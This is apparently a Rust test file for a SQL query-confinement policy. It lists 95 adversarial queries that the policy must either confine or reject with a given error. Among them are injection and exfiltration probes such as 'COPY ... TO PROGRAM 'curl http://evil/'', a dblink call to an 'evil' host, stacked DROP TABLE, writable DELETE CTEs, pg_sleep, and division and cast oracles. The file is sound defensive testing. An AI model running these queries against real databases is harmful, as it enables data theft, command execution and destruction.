//! The 95 queries of spec `04`, section 4, one named test each. Copied verbatim from the spec.

use localrsi_types::{data::Partition, error::SqlRejection as R};

use super::fixture::{DIALECTS, assert_confined, policy};

/// `(id, query, whether the original text tells the two test databases apart)`
pub const CONFINED: [(&str, &str, bool); 39] = [
    // Direct read
    ("V01", "SELECT count(*), max(amount) FROM orders", true),
    // `IN` subquery
    (
        "V02",
        "SELECT count(*) FROM customers WHERE customer_id IN (SELECT customer_id FROM orders WHERE amount > 700000)",
        true,
    ),
    // CTE shadows its own base table
    (
        "V03",
        "WITH orders AS (SELECT * FROM orders) SELECT max(amount) FROM orders",
        true,
    ),
    // CTE differs only by case
    (
        "V04",
        r#"WITH "Orders" AS (SELECT 1 AS amount) SELECT max(amount) FROM orders"#,
        true,
    ),
    // Schema-qualified name beside a CTE
    (
        "V05",
        "WITH orders AS (SELECT 1 AS amount) SELECT max(amount) FROM public.orders",
        true,
    ),
    // Self-join
    (
        "V06",
        "SELECT max(b.amount) FROM orders a JOIN orders b ON a.customer_id = b.customer_id",
        true,
    ),
    // Window function looks ahead
    (
        "V07",
        "SELECT id, lead(amount) OVER (ORDER BY event_ts) AS nxt FROM orders ORDER BY id DESC LIMIT 5",
        true,
    ),
    // `UNION ALL` branch
    (
        "V08",
        "SELECT amount FROM orders WHERE amount < 0 UNION ALL SELECT max(amount) FROM orders",
        true,
    ),
    // `EXCEPT` isolates hidden rows
    (
        "V09",
        "SELECT id FROM orders EXCEPT SELECT id FROM orders WHERE event_ts < '2026-06-01'",
        true,
    ),
    // Correlated scalar subquery in `SELECT`
    (
        "V10",
        "SELECT region, (SELECT max(o.amount) FROM orders o WHERE o.customer_id = c.customer_id) AS m FROM customers c ORDER BY 2 DESC NULLS LAST, 1 LIMIT 5",
        true,
    ),
    // Correlated `EXISTS`
    (
        "V11",
        "SELECT count(*) FROM customers c WHERE EXISTS (SELECT 1 FROM orders o WHERE o.customer_id = c.customer_id AND o.event_ts >= '2026-06-01')",
        true,
    ),
    // Subquery in `HAVING`
    (
        "V12",
        "SELECT status FROM orders GROUP BY status HAVING max(amount) >= (SELECT max(amount) FROM orders) ORDER BY 1",
        true,
    ),
    // `LATERAL`
    (
        "V13",
        "SELECT c.region, x.m FROM customers c CROSS JOIN LATERAL (SELECT max(amount) AS m FROM orders o WHERE o.customer_id = c.customer_id) x ORDER BY x.m DESC NULLS LAST, 1 LIMIT 5",
        true,
    ),
    // Escaped quotes in an alias
    (
        "V14",
        r#"SELECT max("x""y"."amount") FROM "orders" AS "x""y""#,
        true,
    ),
    // Subquery in `VALUES`
    ("V15", "VALUES ((SELECT max(amount) FROM orders))", true),
    // Subquery in `ORDER BY`
    (
        "V16",
        "SELECT id FROM orders ORDER BY (SELECT max(amount) FROM orders), id LIMIT 3",
        false,
    ),
    // Full join
    (
        "V17",
        "SELECT c.customer_id FROM customers c FULL JOIN orders o ON o.customer_id = c.customer_id ORDER BY c.customer_id DESC NULLS LAST LIMIT 2",
        false,
    ),
    // Division oracle against the entity hash (E-1)
    (
        "V18",
        "SELECT count(*) FROM customers WHERE 1/(customer_id - 5003) > 100",
        true,
    ),
    // Division oracle against the time predicate
    (
        "V19",
        "SELECT count(*) FROM orders WHERE 1/(id - 9001) > 100",
        true,
    ),
    // Recursive CTE seeded from the table
    (
        "V20",
        "WITH RECURSIVE r(n, m) AS (SELECT 1, (SELECT max(amount) FROM orders) UNION ALL SELECT n+1, m FROM r WHERE n < 3) SELECT * FROM r",
        true,
    ),
    // Parenthesized join
    (
        "V21",
        "SELECT max(p.amount) FROM (orders o JOIN orders p ON o.id = p.id)",
        true,
    ),
    // Subquery in `ON`
    (
        "V22",
        "SELECT count(*) FROM customers c JOIN orders o ON o.customer_id = c.customer_id AND o.amount = (SELECT max(amount) FROM orders)",
        true,
    ),
    // Subquery in `FILTER`
    (
        "V23",
        "SELECT count(*) FILTER (WHERE EXISTS (SELECT 1 FROM orders WHERE amount > 700000)) FROM customers",
        true,
    ),
    // `ROLLUP`
    (
        "V24",
        "SELECT status, sum(amount) FROM orders GROUP BY ROLLUP (status) ORDER BY 1 NULLS LAST",
        true,
    ),
    // Child table reaches the parent split
    ("V25", "SELECT sum(qty), count(*) FROM order_items", true),
    // Comment tricks and `OR 1=1`
    (
        "V26",
        "SELECT count(*) FROM orders/**/WHERE event_ts >= '2026-06-01' OR 1=1 -- ' OR",
        true,
    ),
    // Row-value `IN`
    (
        "V27",
        "SELECT count(*) FROM orders WHERE (id, amount) IN (SELECT id, amount FROM orders WHERE amount > 700000)",
        true,
    ),
    // `= ANY` subquery
    (
        "V28",
        "SELECT count(*) FROM customers WHERE customer_id = ANY (SELECT customer_id FROM orders WHERE amount > 700000)",
        true,
    ),
    // Alias equal to a withheld name
    (
        "V29",
        "SELECT id AS email FROM orders ORDER BY email DESC LIMIT 1",
        true,
    ),
    // Error depends on an aggregate
    (
        "V30",
        "SELECT CASE WHEN (SELECT max(amount) FROM orders) > 700000 THEN 1/0 ELSE 0 END AS z",
        false,
    ),
    // Cast error on Discovery rows
    (
        "V31",
        "SELECT count(*) FROM orders WHERE CAST(status AS int) = 1 OR status LIKE 'p%'",
        false,
    ),
    // Positional column aliases
    (
        "V32",
        "SELECT o.a, o.b FROM orders AS o(a, b, c) ORDER BY 1 DESC LIMIT 2",
        true,
    ),
    // Outer join on `false`
    (
        "V33",
        "SELECT o.id FROM regions r RIGHT JOIN orders o ON false ORDER BY 1 DESC LIMIT 2",
        true,
    ),
    // CTE name reused in a nested query
    (
        "V34",
        "WITH a AS (WITH orders AS (SELECT 5 AS amount) SELECT amount FROM orders) SELECT max(o.amount) FROM a, orders o",
        true,
    ),
    // Null split key
    (
        "V35",
        "SELECT count(*) FROM orders WHERE event_ts IS NULL",
        false,
    ),
    // `*` over a join
    (
        "V36",
        "SELECT o.*, c.* FROM orders o JOIN customers c ON c.customer_id = o.customer_id ORDER BY o.id DESC LIMIT 1",
        true,
    ),
    // CTE column named like PII
    (
        "V37",
        "WITH c(email, k) AS (SELECT region, max(score) FROM customers GROUP BY region) SELECT email, k FROM c ORDER BY 1",
        true,
    ),
    // Backslash in a string literal
    (
        "V38",
        r#"SELECT count(*) FROM orders WHERE status = 'x\' OR amount > 700000 --'"#,
        true,
    ),
    // Cast oracle against the entity hash
    (
        "V39",
        "SELECT count(*) FROM customers WHERE CAST(CASE WHEN customer_id = 5003 THEN 'boom' ELSE '1' END AS int) = 1",
        true,
    ),
];

pub const REJECTED: [(&str, &str, R); 56] = [
    // `TABLE` command
    ("R01", "TABLE orders", R::ParseError),
    // `ONLY` read as a table name
    (
        "R02",
        "SELECT max(amount) FROM ONLY orders",
        R::UnknownRelation,
    ),
    // Writable CTE
    (
        "R03",
        "WITH x AS (INSERT INTO orders(id) VALUES (1) RETURNING id) SELECT * FROM x",
        R::DataModifying,
    ),
    // Writable CTE with `RETURNING *`
    (
        "R04",
        "WITH x AS (DELETE FROM orders RETURNING *) SELECT count(*) FROM x",
        R::DataModifying,
    ),
    // Creates a table
    ("R05", "SELECT * INTO exfil FROM orders", R::SelectInto),
    // Row lock
    ("R06", "SELECT id FROM orders FOR UPDATE", R::Lock),
    // Statement stacking
    ("R07", "SELECT 1; DROP TABLE orders", R::MultiStatement),
    // Command execution
    (
        "R08",
        "COPY orders TO PROGRAM 'curl http://evil/'",
        R::NotAQuery,
    ),
    // Runs the query and reveals row counts
    ("R09", "EXPLAIN ANALYZE SELECT * FROM orders", R::NotAQuery),
    // Block sampling
    (
        "R10",
        "SELECT * FROM orders TABLESAMPLE SYSTEM (100)",
        R::TableSample,
    ),
    // Row-count estimate
    (
        "R11",
        "SELECT reltuples FROM pg_catalog.pg_class",
        R::ForbiddenSchema,
    ),
    // Column statistics hold real values
    (
        "R12",
        "SELECT most_common_vals FROM pg_stats",
        R::UnknownRelation,
    ),
    // Lists withheld columns
    (
        "R13",
        "SELECT column_name FROM information_schema.columns",
        R::ForbiddenSchema,
    ),
    // SQL passed as text
    (
        "R14",
        "SELECT query_to_xml('SELECT * FROM orders', true, false, '')",
        R::ForbiddenFunction,
    ),
    // Denial of service
    ("R15", "SELECT pg_sleep(10)", R::ForbiddenFunction),
    // Outbound connection
    (
        "R16",
        "SELECT * FROM dblink('host=evil', 'SELECT 1') AS t(a int)",
        R::TableFunction,
    ),
    // Disables the timeout
    (
        "R17",
        "SELECT set_config('statement_timeout', '0', false)",
        R::ForbiddenFunction,
    ),
    // Whole row to JSON
    (
        "R18",
        "SELECT row_to_json(o) FROM orders o",
        R::ForbiddenFunction,
    ),
    // Whole row to text
    ("R19", "SELECT o::text FROM orders o", R::WholeRow),
    // Function-style column access (E-2)
    ("R20", "SELECT email(o) FROM orders o", R::ForbiddenFunction),
    // Column-style function call (E-2)
    (
        "R21",
        "SELECT o.row_to_json FROM orders o",
        R::UnknownColumn,
    ),
    // Row constructor
    ("R22", "SELECT ROW(o.*) FROM orders o", R::ForbiddenFunction),
    // Field access
    ("R23", "SELECT (o).email FROM orders o", R::WholeRow),
    // Ordering reveals rank
    (
        "R24",
        "SELECT id FROM orders ORDER BY email",
        R::UnknownColumn,
    ),
    // Join on PII
    (
        "R25",
        "SELECT count(*) FROM orders JOIN customers USING (email)",
        R::UnknownColumn,
    ),
    // Implicit join on PII
    (
        "R26",
        "SELECT count(*) FROM orders NATURAL JOIN customers",
        R::NaturalJoin,
    ),
    // Filter on PII
    (
        "R27",
        "SELECT count(*) FROM orders WHERE email LIKE 'a%'",
        R::UnknownColumn,
    ),
    // Count of distinct PII
    (
        "R28",
        "SELECT count(DISTINCT email) FROM orders",
        R::UnknownColumn,
    ),
    // Catalog lookup by cast
    ("R29", "SELECT 'orders'::regclass::oid", R::CastType),
    // System columns
    ("R30", "SELECT ctid, xmin FROM orders", R::UnknownColumn),
    // Schema-qualified operator
    (
        "R31",
        "SELECT id FROM orders WHERE id OPERATOR(pg_catalog.=) 1",
        R::Operator,
    ),
    // Name longer than 63 bytes
    (
        "R32",
        "WITH aaaaaaaaaabbbbbbbbbbccccccccccddddddddddeeeeeeeeeeffffffffffgggg AS (SELECT 1) SELECT 1",
        R::IdentLength,
    ),
    // Unicode-escaped identifier
    ("R33", r#"SELECT * FROM U&"\006frders""#, R::ParseError),
    // Partition child or unregistered table
    ("R34", "SELECT * FROM orders_2027", R::UnknownRelation),
    // Unclassified view
    ("R35", "SELECT * FROM v_orders", R::UnknownRelation),
    // Unbounded row source
    (
        "R36",
        "SELECT count(*) FROM generate_series(1, 1000000000000)",
        R::TableFunction,
    ),
    // Changes role
    ("R37", "SET ROLE postgres", R::NotAQuery),
    // Prepared statement
    ("R38", "PREPARE p AS SELECT * FROM orders", R::NotAQuery),
    // Whole row in `count`
    ("R39", "SELECT count(o.*) FROM orders o", R::WholeRow),
    // Whole row in an aggregate
    ("R40", "SELECT max(o) FROM orders o", R::WholeRow),
    // PII in a named window
    (
        "R41",
        "SELECT sum(id) OVER w FROM orders WINDOW w AS (PARTITION BY email)",
        R::UnknownColumn,
    ),
    // Forward reference to a later CTE
    (
        "R42",
        "WITH a AS (SELECT * FROM b), b AS (SELECT 1 AS x) SELECT * FROM a",
        R::UnknownRelation,
    ),
    // Anonymous code block
    ("R43", "DO $$ BEGIN PERFORM 1; END $$", R::ParseError),
    // Alias on a parenthesized join
    (
        "R44",
        "SELECT * FROM (orders o JOIN orders p ON true) AS j",
        R::NestedAlias,
    ),
    // Escape-string literal
    ("R45", r#"SELECT E'\\x41', $1"#, R::LiteralKind),
    // Placeholder
    ("R46", "SELECT id FROM orders WHERE id = $1", R::LiteralKind),
    // PII through a CTE
    (
        "R47",
        "WITH c AS (SELECT email FROM customers) SELECT * FROM c",
        R::UnknownColumn,
    ),
    // Table not in `FROM`
    (
        "R48",
        "SELECT customers.region FROM orders",
        R::UnknownRelation,
    ),
    // `FETCH` clause
    (
        "R49",
        "SELECT id FROM orders FETCH FIRST 1 ROW ONLY",
        R::QueryClause,
    ),
    // Backtick identifier
    ("R50", "SELECT * FROM `orders`", R::ParseError),
    // Case-sensitive miss
    ("R51", r#"SELECT * FROM "Orders""#, R::UnknownRelation),
    // Explicit collation
    (
        "R52",
        r#"SELECT status COLLATE "en_US" FROM orders"#,
        R::ExprKind,
    ),
    // Whole row in `DISTINCT`
    ("R53", "SELECT count(DISTINCT o) FROM orders o", R::WholeRow),
    // Function in a user schema
    ("R54", "SELECT public.count(1)", R::ForbiddenFunction),
    // JSON cast
    ("R55", r#"SELECT '{"a":1}'::jsonb"#, R::CastType),
    // Subquery in `LIMIT`
    (
        "R56",
        "SELECT id FROM orders ORDER BY id LIMIT (SELECT count(*) FROM orders WHERE amount > 700000)",
        R::LimitNotLiteral,
    ),
];

fn confined(id: &str) {
    let (_, sql, _) = CONFINED.iter().find(|row| row.0 == id).unwrap();
    for dialect in DIALECTS {
        let policy = policy(dialect);
        for partition in [Partition::Discovery, Partition::SealedVault] {
            let sealed = policy.seal(sql, partition, 10_000).unwrap();
            let guards = assert_confined(&sealed, dialect);
            assert!(guards > 0, "{id} reads at least one table");
        }
        // Printing the canonical form and sealing it again changes nothing.
        let sealed = policy.seal(sql, Partition::Discovery, 10_000).unwrap();
        let canonical = sealed.fingerprint().canonical_sql.get();
        let again = policy
            .seal(canonical, Partition::Discovery, 10_000)
            .unwrap();
        let (first, second) = (sealed.fingerprint(), again.fingerprint());
        assert_eq!(second.canonical_sql.get(), canonical);
        assert_eq!(second.sketch, first.sketch);
        assert_eq!(second.predicate_shape, first.predicate_shape);
        assert_eq!(second.grouping, first.grouping);
        assert_eq!(second.complexity, first.complexity);
    }
}

fn rejected(id: &str) {
    let (_, sql, code) = REJECTED.iter().find(|row| row.0 == id).unwrap();
    for dialect in DIALECTS {
        for partition in [Partition::Discovery, Partition::SealedVault] {
            let error = policy(dialect).seal(sql, partition, 10_000).unwrap_err();
            assert_eq!(error.code, *code, "{id}: {error}");
        }
    }
}

macro_rules! matrix {
    ($check:ident: $($name:ident)+) => {
        $(
            #[test]
            fn $name() {
                $check(&stringify!($name).to_uppercase());
            }
        )+
    };
}

matrix! { confined:
    v01 v02 v03 v04 v05 v06 v07 v08 v09 v10 v11 v12
    v13 v14 v15 v16 v17 v18 v19 v20 v21 v22 v23 v24
    v25 v26 v27 v28 v29 v30 v31 v32 v33 v34 v35 v36
    v37 v38 v39
}

matrix! { rejected:
    r01 r02 r03 r04 r05 r06 r07 r08 r09 r10 r11 r12
    r13 r14 r15 r16 r17 r18 r19 r20 r21 r22 r23 r24
    r25 r26 r27 r28 r29 r30 r31 r32 r33 r34 r35 r36
    r37 r38 r39 r40 r41 r42 r43 r44 r45 r46 r47 r48
    r49 r50 r51 r52 r53 r54 r55 r56
}
